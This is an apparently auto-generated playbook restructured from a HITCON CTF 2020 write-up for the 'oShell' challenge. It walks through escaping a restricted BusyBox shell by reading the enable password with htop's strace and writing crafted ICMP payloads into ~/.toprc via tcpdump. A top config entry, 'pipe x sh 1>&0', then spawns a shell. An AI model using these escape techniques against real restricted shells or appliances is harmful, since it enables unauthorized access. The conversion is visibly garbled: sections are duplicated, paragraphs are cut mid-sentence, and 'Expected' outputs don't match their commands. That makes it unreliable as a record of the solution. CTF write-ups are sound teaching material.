# oShell

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8ED7DC03A6000D8D`
> Repository: FrenchRoomba/ctf-writeup-HITCON-CTF-2020
> Original path: oShell/README.md
> Source: https://github.com/FrenchRoomba/ctf-writeup-HITCON-CTF-2020/blob/0cfe3b00bd27a0fdef49e9bd233914674475bf3c/oShell/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

Simple shell escaping! (Same team-token keeps in the same environment) ssh oshell@{target_ip} (pwd=<REDACTED_SECRET> Author: Orange

## Concept

Simple shell escaping! (Same team-token keeps in the same environment) ssh oshell@{target_ip} (pwd=<REDACTED_SECRET> Author: Orange

## Objective

Reproduce the documented solution for oShell and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Short Solution
- Short Solution (command 2)
- Initial Recon
- Initial Recon (command 2)

## Tools

python, file, tcpdump, strace

## Phases

### exploitation: Short Solution

Connecting to the server gives users a restricted shell. This shell can execute htop and enable. By using htop to run strace on the enable process, it is possible to see the secret enable password, granting access to more commands. The elevated command shell enables the extra command tcpdump. This can be used to write semi-arbitrary data (encapsulated packet payloads) contents to an arbitrary file, in this case, the configuration file for the top utility: Running ping from the environment allows

```bash
tcpdump -w /home/oShell/.toprc -s 500 icmp
```

**Expected:** gives users a restricted shell.

### exploitation: Short Solution (command 2)

Connecting to the server gives users a restricted shell. This shell can execute htop and enable. By using htop to run strace on the enable process, it is possible to see the secret enable password, granting access to more commands. The elevated command shell enables the extra command tcpdump. This can be used to write semi-arbitrary data (encapsulated packet payloads) contents to an arbitrary file, in this case, the configuration file for the top utility: Running ping from the environment allows

```bash
pipe	x	sh 1>&0
```

**Expected:** gives users a restricted shell.

### recon: Initial Recon

When connecting to the server we need to specify a "team-token", which grants us access to a segregated container. This will come in handy later. This command shell looks like it's fairly restricted, and doesn't seem to be based on any existing shell. We are able to get a list of commands we can run using help: We can also see that most of these binaries are just applets compiled in to BusyBox: At this stage, we can get some hints from the wonderfully useful GTFOBins project. This helps us figur

```bash
ssh oshell@{target_ip}
oshell@{target_ip}'s password:
Team token: <REDACTED_SECRET>
[*] Initializing instance...

Welcome to
        __  _            _  _
  ___  / _\| |__    ___ | || |
 / _ \ \ \ | '_ \  / _ \| || |
| (_) |_\ \| | | ||  __/| || |
 \___/ \__/|_| |_| \___||_||_|

shell~$
```

**Expected:** oshell~$ ping --help
BusyBox v1.27.2 (2018-06-06 09:08:44 UTC) multi-call binary.
[...]

### recon: Initial Recon (command 2)

When connecting to the server we need to specify a "team-token", which grants us access to a segregated container. This will come in handy later. This command shell looks like it's fairly restricted, and doesn't seem to be based on any existing shell. We are able to get a list of commands we can run using help: We can also see that most of these binaries are just applets compiled in to BusyBox: At this stage, we can get some hints from the wonderfully useful GTFOBins project. This helps us figur

```bash
oshell~$ help
Available commands:
  help
  exit
  id
  ping
  ping6
  traceroute
  traceroute6
  arp
  netstat
  top
  htop
  enable
```

**Expected:** oshell~$ ping --help
BusyBox v1.27.2 (2018-06-06 09:08:44 UTC) multi-call binary.
[...]

### exploitation: Elevated Shell

With the binaries we have access to there is no direct way to break out of the restricted shell. Instead, we can focus on elevating our shell using the enable command. This command asks for a password: We can use the strace functionality of htop to analyze the process and determine what it is doing. When we run the enable command, we don't see an entry in htop: This tells us that the enable command is part of the oShell.py script, rather than an external binary. Now we know what process it is, w

```bash
oshell~$ enable
Password:
<REDACTED_SECRET> password :(
```

**Expected:** {st_mode=S_IFCHR|0666, st_rdev=makedev(5, 0), ...}) = 0
ioctl(3, TIOCGWINSZ, {ws_row=0, ws_col=0, ws_xpixel=0, ws_ypixel=0}) = 0
ioctl(3, TCGETS, {B38400 opost isig icanon echo ...}) = 0
ioctl(3, TCGETS, {B38400 opost isig icanon echo ...}) = 0
ioctl(3, SNDCTL_TMR_CONTINUE or TCSETSF, {B38400 opost isig icanon -echo ...}) =
writev(3, [{iov_base="Password: ", iov_len=10}, {iov_base=NULL, iov_len=0}], 2)
readv(3, [{iov_base="", iov_len=0}, {iov_base="test\n", iov_len=1024}], 2) = 5
ioctl(3, TCGETS, {B38400 opost isig icanon -echo ...}) = 0
ioctl(3, SNDCTL_TMR_CONTINUE or TCSETSF, {B38400 opost isig icanon echo ...}) =
writev(3, [{iov_base="", iov_len=0}, {iov_base="\n", iov_len=1}], 2) = 1
close(3)                                = 0
open("/enable.secret", O_RDONLY)        = 3
fstat(3, {st_mode=S_IFREG|0444, st_size=31, ...}) = 0
fstat(3, {st_mode=S_IFREG|0444, st_size=31, ...}) = 0
lseek(3, 0, SEEK_CUR)                   = 0
lseek(3, 0, SEEK_CUR)                   = 0
readv(3, [{iov_base

### exploitation: Elevated Shell (command 2)

With the binaries we have access to there is no direct way to break out of the restricted shell. Instead, we can focus on elevating our shell using the enable command. This command asks for a password: We can use the strace functionality of htop to analyze the process and determine what it is doing. When we run the enable command, we don't see an entry in htop: This tells us that the enable command is part of the oShell.py script, rather than an external binary. Now we know what process it is, w

```bash
PID USER      PRI  NI  VIRT   RES   SHR S CPU% MEM%   TIME+  Command
   11 oShell     20   0  3512  1120   868 R  0.0  0.0  0:00.04 htop
    1 root       20   0  1492     4     0 S  0.0  0.0  0:00.26 sleep 300
    6 oShell     20   0 34516  5492  2040 S  0.0  0.0  0:00.35 python /oShell.py
```

**Expected:** {st_mode=S_IFCHR|0666, st_rdev=makedev(5, 0), ...}) = 0
ioctl(3, TIOCGWINSZ, {ws_row=0, ws_col=0, ws_xpixel=0, ws_ypixel=0}) = 0
ioctl(3, TCGETS, {B38400 opost isig icanon echo ...}) = 0
ioctl(3, TCGETS, {B38400 opost isig icanon echo ...}) = 0
ioctl(3, SNDCTL_TMR_CONTINUE or TCSETSF, {B38400 opost isig icanon -echo ...}) =
writev(3, [{iov_base="Password: ", iov_len=10}, {iov_base=NULL, iov_len=0}], 2)
readv(3, [{iov_base="", iov_len=0}, {iov_base="test\n", iov_len=1024}], 2) = 5
ioctl(3, TCGETS, {B38400 opost isig icanon -echo ...}) = 0
ioctl(3, SNDCTL_TMR_CONTINUE or TCSETSF, {B38400 opost isig icanon echo ...}) =
writev(3, [{iov_base="", iov_len=0}, {iov_base="\n", iov_len=1}], 2) = 1
close(3)                                = 0
open("/enable.secret", O_RDONLY)        = 3
fstat(3, {st_mode=S_IFREG|0444, st_size=31, ...}) = 0
fstat(3, {st_mode=S_IFREG|0444, st_size=31, ...}) = 0
lseek(3, 0, SEEK_CUR)                   = 0
lseek(3, 0, SEEK_CUR)                   = 0
readv(3, [{iov_base

### exploitation: Elevated Shell (command 3)

With the binaries we have access to there is no direct way to break out of the restricted shell. Instead, we can focus on elevating our shell using the enable command. This command asks for a password: We can use the strace functionality of htop to analyze the process and determine what it is doing. When we run the enable command, we don't see an entry in htop: This tells us that the enable command is part of the oShell.py script, rather than an external binary. Now we know what process it is, w

```bash
oshell~$ enable
Password:
<REDACTED_SECRET> oshell~#
```

**Expected:** {st_mode=S_IFCHR|0666, st_rdev=makedev(5, 0), ...}) = 0
ioctl(3, TIOCGWINSZ, {ws_row=0, ws_col=0, ws_xpixel=0, ws_ypixel=0}) = 0
ioctl(3, TCGETS, {B38400 opost isig icanon echo ...}) = 0
ioctl(3, TCGETS, {B38400 opost isig icanon echo ...}) = 0
ioctl(3, SNDCTL_TMR_CONTINUE or TCSETSF, {B38400 opost isig icanon -echo ...}) =
writev(3, [{iov_base="Password: ", iov_len=10}, {iov_base=NULL, iov_len=0}], 2)
readv(3, [{iov_base="", iov_len=0}, {iov_base="test\n", iov_len=1024}], 2) = 5
ioctl(3, TCGETS, {B38400 opost isig icanon -echo ...}) = 0
ioctl(3, SNDCTL_TMR_CONTINUE or TCSETSF, {B38400 opost isig icanon echo ...}) =
writev(3, [{iov_base="", iov_len=0}, {iov_base="\n", iov_len=1}], 2) = 1
close(3)                                = 0
open("/enable.secret", O_RDONLY)        = 3
fstat(3, {st_mode=S_IFREG|0444, st_size=31, ...}) = 0
fstat(3, {st_mode=S_IFREG|0444, st_size=31, ...}) = 0
lseek(3, 0, SEEK_CUR)                   = 0
lseek(3, 0, SEEK_CUR)                   = 0
readv(3, [{iov_base

### analysis: Break Out Part 1 - Journey to File Write

Now we have our elevated shell, we can see we get some extra commands available to us: The most interesting of these is tcpdump. This allows us to write a pcap file to an arbitrary location on disk using the -w flag consisting of packets received from the network. Unfortunately, the contents of this file cannot be directly controlled as it encapsulates each packet with a pcap header in the file. Fortunately, many Linux utilities are lenient in their parsing of configuration files and so it is li

```bash
(enabled) oshell~# help
Available commands:
  help
  exit
  id
  ping
  ping6
  traceroute
  traceroute6
  arp
  netstat
  top
  htop
  ifconfig
  tcpdump
  enable
```

### analysis: Break Out Part 1 - Journey to File Write (command 2)

Now we have our elevated shell, we can see we get some extra commands available to us: The most interesting of these is tcpdump. This allows us to write a pcap file to an arbitrary location on disk using the -w flag consisting of packets received from the network. Unfortunately, the contents of this file cannot be directly controlled as it encapsulates each packet with a pcap header in the file. Fortunately, many Linux utilities are lenient in their parsing of configuration files and so it is li

```bash
ping --help
BusyBox v1.27.2 (2018-06-06 09:08:44 UTC) multi-call binary.
```

### analysis: Break Out Part 1 - Journey to File Write (command 3)

Now we have our elevated shell, we can see we get some extra commands available to us: The most interesting of these is tcpdump. This allows us to write a pcap file to an arbitrary location on disk using the -w flag consisting of packets received from the network. Unfortunately, the contents of this file cannot be directly controlled as it encapsulates each packet with a pcap header in the file. Fortunately, many Linux utilities are lenient in their parsing of configuration files and so it is li

```py
payload = "payload goes here"
parsed[ICMP].load = parsed[ICMP].load[0:len(parsed[ICMP].load) - len(payload)] + payload
```

### exploitation: Break Out Part 2 - Shell City

Now we can concerntrate on getting a shell. One option is to use the post-rotate command feature in tcpdump, but we investigated this and found the use of top would be simpler due to it executing our process already attached to our TTY. The top command will read configuration from ~/.toprc. This allows us to specify arbitrary commands for top to execute through the "Inspect" function. This is discussed in the top GTFOBins page. To begin, we need the full, expanded path to the .toprc file, which

Documented artifact:
pipe	x	sh 1>&0

**Expected:** Wrote configuration to '/home/oShell//.toprc'

### analysis: Break Out Part 3 - All together now

Putting this together, we can run our ICMP modification script on a server we control. We can run tcpdump -w /home/oShell/.toprc -s 500 icmp to capture ICMP packets and write them to our .toprc file. Lastly, we can run ping [our-server-ip] -c 1 to send a packet and wait for the response. This writes a strange, but still valid, file that top can interpret as a configuration. Now we open top, press shift + y to inspect a process, return to select the default PID, then select x (the name of the com

```bash
/ $ ./readflag
<REDACTED_FLAG>
```

**Expected:** / $ ls -lah
total 908
drwxr-xr-x    1 root     root        4.0K Nov 28 04:21 .
drwxr-xr-x    1 root     root        4.0K Nov 28 04:21 ..
-rwxr-xr-x    1 root     root           0 Nov 28 04:21 .dockerenv
drwxr-xr-x    1 root     root        4.0K Nov 27 19:58 bin
drwxr-xr-x    5 root     root         340 Nov 28 04:21 dev
-r--r--r--    1 1002     1002          31 Nov 28 04:21 enable.secret
drwxr-xr-x    1 root     root        4.0K Nov 28 04:21 etc
-r--------    1 root     root          35 Nov 26 10:44 flag
drwxr-xr-x    1 root     root        4.0K Nov 27 19:58 home
drwxr-xr-x    1 root     root        4.0K Nov 27 19:58 lib
drwxr-xr-x    5 root     root        4.0K Mar  6  2019 media
drwxr-xr-x    2 root     root        4.0K Mar  6  2019 mnt
-rwxrwxr--    1 root     root        3.8K Nov 25 10:23 oShell.py
dr-xr-xr-x 1004 root     root           0 Nov 28 04:21 proc
-rwsr-sr-x    1 root     root      825.4K Nov 19 10:54 readflag
drwx------    2 root     root        4.0K Mar  6  2019 root
drw

## Source

- Repository: `FrenchRoomba/ctf-writeup-HITCON-CTF-2020`
- Path: `oShell/README.md`
- Commit: `0cfe3b00bd27a0fdef49e9bd233914674475bf3c`
- URL: https://github.com/FrenchRoomba/ctf-writeup-HITCON-CTF-2020/blob/0cfe3b00bd27a0fdef49e9bd233914674475bf3c/oShell/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
